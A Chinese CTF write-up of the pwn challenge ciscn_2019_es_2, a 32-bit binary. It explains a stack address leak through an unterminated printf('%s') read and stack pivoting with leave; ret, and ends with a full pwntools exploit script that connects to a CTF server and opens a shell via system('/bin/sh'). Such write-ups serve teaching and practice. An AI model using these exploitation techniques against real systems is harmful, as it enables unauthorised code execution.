---
title: pwn解题-ciscn_2019_es_2
date: 2026-12-09 18:06:10
description: 32 位、NX 开启、No PIE，程序里有 system@plt 却没有 /bin/sh，而 read 最多读到刚好盖住返回地址，ROP 空间不够。第一次输入用 printf("%s") 越界读泄露出 buf 的栈地址，第二次在 buf 里布置假栈（system + "/bin/sh"），再用 leave; ret 做栈迁移，把 ESP 搬到 buf 上执行 system("/bin/sh") 拿 shell。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - 栈迁移
---

file

```text
chall: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=88938f6e63cc4e27018f9032c4934e0a377712d1, not stripped
```

checksec

```text
RELRO          Stack Canary     CFI      NX          PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  No Canary Found  Unknown  NX enabled  PIE Disabled  No RPATH  No RUNPATH  78 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         N/A      0          0            chall
```

main函数

![main 函数反编译](/images/posts/ciscn_2019_es_2/image.png)

hack  主程序导入了system，有固定地址的 system@plt，但我们还需要 /bin/sh

![system@plt](/images/posts/ciscn_2019_es_2/image-2.png)

vul();

![vul 函数](/images/posts/ciscn_2019_es_2/image-1.png)

```c
memset(local_2c,0,0x20);
```

从栈变量 local_2c 的起始地址开始，连续将 0x20（即十进制的 32）个字节全部清零。

![栈布局](/images/posts/ciscn_2019_es_2/image-3.png)

看一下栈布局

```text
低地址
┌────────────────────────────┐
│ buf                        │  0x20 字节实际缓冲区
│                            │
├────────────────────────────┤
│ 编译器对齐空间             │  8 字节
├────────────────────────────┤ ← EBP
│ saved EBP                  │  偏移 0x28
├────────────────────────────┤
│ 返回地址                   │  偏移 0x2c
└────────────────────────────┘
高地址
```

虽然system的地址被固定了，但我们还需要/bin/sh，所以目前来看还是一道ret2libc
但是read函数最多读入0x30 字节，刚好覆盖了返回地址，但是我们后面还有gadget啊
没有足够空间读入完整payload，所以这道题目需要用到栈迁移,把 ESP 指向我们控制的 buf，让后面的 ret 从 buf 中取地址,而不需要在栈上再准备system 的返回地址，system 的参数

为什么 leave 能迁移栈
32位下等价于

```nasm
mov esp, ebp
pop ebp
```

我们让ebp等于buf的地址，再让esp等于ebp，栈就迁移到 buf 了

泄露栈地址
read() 只负责读入指定数据，不会自动在末尾补 \0
C 语言字符串通过 \0 判断结尾，printf("%s", s) 遇到 00 才停止。
printf("Hello, %s\n", buf); %s 从 buf 开始逐字节输出，先输出 40 个 A，然后检查下一个字节，发现没有\0，printf 不知道应该停止，继续把 saved EBP 的字节输出。----栈地址泄露。严格来说，它是 %s 没有遇到 \0 造成的越界读，不是格式化字符串漏洞

```python
io.sendafter(b"What's your name?", b"A" * 0x28) #发送恰好 40 个 A，到达 saved EBP 前面，不用sendline()，因为它会额外发送换行符 \n，可能覆盖 saved EBP

io.recvuntil(b"Hello, " + b"A" * 0x28)

#得到的是main() 的 EBP，转成vul() 的 EBP
main_ebp = u32(io.recvn(4))  #读取接下来的 4 字节，并还原成 32 位地址 
buf_addr = main_ebp - 0x38  #
```

在第二次输入，我们就要布置栈上的内容并迁移
找gadget和字符串

```text
system@plt = 0x08048400
leave; ret = 0x080485fd
```

详细的布置看exploit

写exploit

```python
from pwn import *
import sys

context.binary = elf = ELF("./chall", checksec=False)
context.arch = "i386"

io = remote("937062cdd7a2cfaeb76268a6.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="937062cdd7a2cfaeb76268a6.tcp-ctf2.dasctf.com")

SYSTEM = elf.plt["system"]   # 0x08048400
LEAVE_RET = 0x080485FD


def exploit(io):
    # ---------- 第一次输入：泄露 main_ebp ----------
    io.sendafter(b"What's your name?", b"A" * 0x28)

    io.recvuntil(b"Hello, " + b"A" * 0x28)
    main_ebp = u32(io.recvn(4))

    buf_addr = main_ebp - 0x38
    binsh_addr = buf_addr + 0x10

    
    # ---------- 第二次输入：假栈 + 栈迁移 ----------
    payload = flat(
        0,              # 0x00：假 EBP
        SYSTEM,         # 0x04：迁移后 ret 到 system@plt
        0xDEADBEEF,     # 0x08：system 的返回地址，退出 shell 后崩溃无影响
        binsh_addr,     # 0x0c：system 的参数
        b"/bin/sh\x00", # 0x10：参数字符串
    )

    payload = payload.ljust(0x28, b"B")  #如果 payload 当前的字节长度不足 0x28（即十进制的 40 字节），就在它的右侧用字节 b"B" 补齐，直到总长度恰好达到 40 字节为止。
    payload += p32(buf_addr)   # 覆盖 saved EBP
    payload += p32(LEAVE_RET)  # 覆盖返回地址

    assert len(payload) == 0x30

    # 不要用 sendline，保持精确的 0x30 字节
    io.send(payload)
    io.interactive()

exploit(io)
```

AI：
以后如何识别这种题
看到下面几个特征，就应该想到栈迁移：

1. 溢出只能覆盖 saved EBP 和返回地址，ROP 空间不足。
2. 返回地址之前有一大片可控数据。
3. 程序能泄露栈地址，或者能迁移到固定的 .bss。
4. 程序里存在 leave; ret。
5. 有两次输入：常见分工是第一次泄露，第二次布置并触发。

这道题最值得记住的不是具体地址，而是：
输入一泄露栈地址，输入二把 ROP 放进 buf；用 saved EBP 指向 buf，再用 leave; ret 完成栈迁移。
